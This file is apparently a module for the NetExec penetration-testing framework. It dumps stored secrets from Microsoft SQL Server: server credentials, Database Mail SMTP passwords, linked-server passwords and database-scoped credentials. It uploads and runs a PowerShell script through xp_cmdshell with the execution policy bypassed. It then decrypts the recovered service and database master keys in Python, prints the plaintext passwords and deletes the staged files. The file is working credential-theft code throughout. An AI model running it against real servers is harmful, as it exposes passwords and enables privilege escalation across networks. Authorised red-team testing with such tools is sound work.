# Module writen by @Defte_ based on the work of the following persons:
# Antti Rantasaari: https://www.netspi.com/blog/technical-blog/adversary-simulation/decrypting-mssql-credential-passwords/
# Scott Sutherland: https://www.netspi.com/blog/technical-blog/network-pentesting/hijacking-sql-server-credentials-with-agent-jobs-for-domain-privilege-escalation/
# And the following PowerShell scripts made by the same persons:
# https://github.com/NetSPI/Powershell-Modules

from pathlib import Path
from datetime import datetime

from Cryptodome.Cipher import AES, DES3

from nxc.helpers.misc import CATEGORY
from nxc.paths import DATA_PATH, TMP_PATH
from nxc.protocols.mssql.mssqlexec import MSSQLEXEC


class NXCModule:
    name = "mssql_syscredentials"
    description = "Dumps MSSQL syscredentials, Database Mail and linked server passwords"
    supported_protocols = ["mssql"]
    category = CATEGORY.CREDENTIAL_DUMPING

    def __init__(self, context=None, module_options=None):
        # Fallback only: the SQL service account can usually write here but not delete,
        # so we resolve its own TEMP at runtime (see resolve_temp_dir).
        self.default_tmp_dir = "C:\\Windows\\Temp"
        stamp = datetime.now().strftime("%Y%m%d%H%M%S")
        self.script_name = f"mssql_syscredentials{stamp}.ps1"
        # The script writes its output here and we pull it back with get_file(), rather
        # than reading xp_cmdshell stdout which is wrapped into 255-char rows.
        self.output_name = f"mssql_syscredentials{stamp}.log"
        self.timeout = 60

    def options(self, context, module_options):
        """No option available"""

    def resolve_temp_dir(self, exec_method):
        r"""Return the TEMP directory of the account that runs the SQL Server service.

        GetSpecialFolder(2) is the service account's own temp, where (unlike
        C:\\Windows\\Temp on a hardened host) it can both write and delete the script.
        Falls back to C:\\Windows\\Temp if OLE Automation is unavailable.
        """
        exec_method.backup_and_enable("advanced options")
        exec_method.backup_and_enable("Ole Automation Procedures")
        try:
            rows = self.connection.conn.sql_query("""
            DECLARE @fso INT, @folder INT, @path VARCHAR(8000);
            EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
            EXEC sp_OAMethod @fso, 'GetSpecialFolder', @folder OUT, 2;
            EXEC sp_OAGetProperty @folder, 'Path', @path OUT;
            EXEC sp_OADestroy @folder;
            EXEC sp_OADestroy @fso;
            SELECT @path AS path;
            """)
        except Exception as e:
            self.logger.debug(f"Could not resolve service account TEMP, using fallback: {e}")
            rows = None
        finally:
            exec_method.restore("Ole Automation Procedures")
            exec_method.restore("advanced options")

        if rows and rows[0]:
            val = next(iter(rows[0].values()))
            resolved = (val.decode("cp850") if isinstance(val, bytes) else str(val)).strip()
            if resolved:
                self.logger.debug(f"Resolved service account TEMP to {resolved}")
                return resolved
        self.logger.debug(f"Falling back to {self.default_tmp_dir} for script staging")
        return self.default_tmp_dir

    @staticmethod
    def decrypt_secret(service_key, blob):
        """Decrypt a SQL-encrypted secret (credential imageval or linked-server pwdhash).

        The PowerShell side already turned the DPAPI-protected Service Master Key into
        the raw symmetric service key. Here we only do the symmetric layer: the secret
        is AES-256-CBC (32-byte key) or 3DES-CBC (16-byte key), with no padding. Layout
        of the blob is: 4-byte header, IV (block size), then the ciphertext. The decrypted
        plaintext is an 8-byte header, a uint16 length at offset 6, then the UTF-16LE
        password.
        """
        iv_len = 16 if len(service_key) == 32 else 8
        iv = blob[4:4 + iv_len]
        ciphertext = blob[4 + iv_len:]
        # no padding: keep whole blocks only
        ciphertext = ciphertext[: len(ciphertext) - (len(ciphertext) % iv_len)]
        if not ciphertext:
            return ""
        if len(service_key) == 32:
            cipher = AES.new(service_key, AES.MODE_CBC, iv)
        else:
            cipher = DES3.new(service_key, DES3.MODE_CBC, iv)
        plain = cipher.decrypt(ciphertext)
        length = int.from_bytes(plain[6:8], "little")
        return plain[8:8 + length].decode("utf-16-le", errors="replace")

    @staticmethod
    def decrypt_dmk(service_key, eskm):
        """Recover a Database Master Key from its SMK-encrypted (ESKM) copy.

        The ESKM blob is the DMK encrypted with the service key in AES-CBC with a
        zero IV; the plaintext is the raw key followed by PKCS7 padding.
        """
        eskm = eskm[: len(eskm) - (len(eskm) % 16)]
        if not eskm:
            return b""
        plain = AES.new(service_key, AES.MODE_CBC, b"\x00" * 16).decrypt(eskm)
        pad = plain[-1]
        if 1 <= pad <= 16:
            plain = plain[:-pad]
        return plain

    def on_admin_login(self, context, connection):
        self.connection = connection
        self.logger = context.log

        local_script_path = Path(DATA_PATH).joinpath("mssql_syscredentials_module", "mssql_syscredentials.ps1")
        if not Path(local_script_path).is_file():
            self.logger.fail(f"Cannot read {local_script_path}")
            return

        with open(local_script_path) as handle:
            script_content = handle.read()

        exec_method = MSSQLEXEC(self.connection.conn, self.logger)
        temp_dir = self.resolve_temp_dir(exec_method)
        remote_script_path = f"{temp_dir}\\{self.script_name}"
        remote_output_path = f"{temp_dir}\\{self.output_name}"

        exec_method.put_file(script_content.encode(), remote_script_path)
        if not exec_method.file_exists(remote_script_path):
            self.logger.fail(f"Failed to upload script to {remote_script_path} (is 'Ole Automation Procedures' allowed?)")
            return

        # The collection script opens a DAC, DPAPI-unprotects the SMK and walks every
        # database, which easily exceeds the default --mssql-timeout (5s). As such we set the
        # default value to 60 sec. The socket is shared by the connection, so we save the
        # previous timeout and restore it below once our network operations are done,
        # otherwise everything that runs after this module inherits the raised value.
        original_timeout = None
        try:
            original_timeout = self.connection.conn.socket.gettimeout()
            self.connection.conn.socket.settimeout(self.timeout)
            self.logger.debug(f"Raised socket read timeout to {self.timeout}s for script execution")
        except Exception as e:
            self.logger.debug(f"Could not raise socket read timeout: {e}")

        # The PowerShell script reaches each instance's Dedicated Admin Connection
        # (DAC) over the loopback (a local DAC, available by default) and returns the
        # Service Key plus every encrypted secret as hex. All symmetric decryption is
        # done here in Python; see decrypt_secret.
        self.logger.display(f"Copying and executing {remote_script_path}")
        output = ""
        local_output = Path(TMP_PATH) / self.output_name
        leftovers = [remote_script_path, remote_output_path]
        try:
            exec_method.execute(f'powershell.exe -ep Bypass -F "{remote_script_path}" "{remote_output_path}"')
            # The script writes its result to remote_output_path; pull the file back whole
            # (xp_cmdshell stdout would wrap it into 255-char rows and split long records).
            exec_method.get_file(remote_output_path, str(local_output))
            with open(local_output, encoding="utf-8", errors="replace") as handle:
                output = handle.read()
            # Delete both remote files now, but report it only after the creds table so
            # the cleanup line does not scroll the findings off screen.
            exec_method.execute(f'del "{remote_script_path}" "{remote_output_path}"')
            leftovers = [p for p in (remote_script_path, remote_output_path) if exec_method.file_exists(p)]
        finally:
            local_output.unlink(missing_ok=True)
            if original_timeout is not None:
                try:
                    self.connection.conn.socket.settimeout(original_timeout)
                    self.logger.debug(f"Restored socket read timeout to {original_timeout}")
                except Exception as e:
                    self.logger.debug(f"Could not restore socket read timeout: {e}")

        def report_cleanup():
            if leftovers:
                self.logger.fail(f"Failed to delete {', '.join(leftovers)}, remove manually")
            else:
                self.logger.display(f"{remote_script_path} deleted")
                self.logger.display(f"{remote_output_path} deleted")

        keys = {}        # instance (hex) -> service key bytes
        dmks = {}        # (instance hex, database hex) -> database master key bytes
        rows = []        # (instance, credential label, user, password)

        def unhex_str(field):
            return "" if field == "-" else bytes.fromhex(field).decode("utf-8", errors="replace")

        # Pre-scan: a MAIL line marks a CRED (by instance + credential name) as a
        # Database Mail credential and carries its SMTP context, so we can relabel it.
        mail_ctx = {}  # (instance hex, name hex) -> decoded "server:port (account)"
        for line in output.splitlines():
            parts = line.split()
            if parts and parts[0] == "MAIL" and len(parts) >= 4:
                mail_ctx[parts[1], parts[2]] = unhex_str(parts[3])

        for line in output.splitlines():
            parts = line.split()
            if not parts:
                continue
            tag = parts[0]
            try:
                if tag == "SKIP" and len(parts) >= 3:
                    self.logger.fail(unhex_str(parts[2]))
                elif tag == "INST" and len(parts) >= 3:
                    keys[parts[1]] = bytes.fromhex(parts[2])
                elif tag == "CRED" and len(parts) >= 5:
                    inst, name, identity, blob = parts[1], parts[2], parts[3], parts[4]
                    password = self.decrypt_secret(keys[inst], bytes.fromhex(blob))
                    # A Database Mail SMTP credential is an ordinary server credential;
                    # if a MAIL line flagged it, label it as such and show the SMTP
                    # account/server instead of its opaque GUID name.
                    ctx = mail_ctx.get((inst, name))
                    label = f"DatabaseMail: {ctx}" if ctx else unhex_str(name)
                    rows.append((unhex_str(inst), label, unhex_str(identity), password))
                elif tag == "LINK" and len(parts) >= 5:
                    inst, srv, login, blob = parts[1], parts[2], parts[3], parts[4]
                    password = self.decrypt_secret(keys[inst], bytes.fromhex(blob))
                    rows.append((unhex_str(inst), f"LinkedServer: {unhex_str(srv)}", unhex_str(login), password))
                elif tag == "DMK" and len(parts) >= 4:
                    inst, db, blob = parts[1], parts[2], parts[3]
                    if blob != "-":
                        dmks[(inst, db)] = self.decrypt_dmk(keys[inst], bytes.fromhex(blob))
                elif tag == "DSC" and len(parts) >= 6:
                    inst, db, name, identity, blob = parts[1], parts[2], parts[3], parts[4], parts[5]
                    dmk = dmks.get((inst, db))
                    if not dmk:
                        self.logger.debug(f"No usable DMK for database {unhex_str(db)}, skipping scoped credential {unhex_str(name)}")
                        continue
                    password = self.decrypt_secret(dmk, bytes.fromhex(blob))
                    rows.append((unhex_str(inst), f"DBScopedCred [{unhex_str(db)}]: {unhex_str(name)}", unhex_str(identity), password))
            except (ValueError, KeyError) as e:
                self.logger.debug(f"Failed to parse line {line!r}: {e}")

        if not rows:
            report_cleanup()
            return

        headers = ("Instance", "Credential", "User", "Password")
        widths = [max(len(str(r[i])) for r in (*rows, headers)) for i in range(4)]
        self.logger.highlight("  ".join(h.ljust(widths[i]) for i, h in enumerate(headers)))
        self.logger.highlight("  ".join("-" * widths[i] for i in range(4)))
        for row in rows:
            self.logger.highlight("  ".join(str(row[i]).ljust(widths[i]) for i in range(4)))

        report_cleanup()
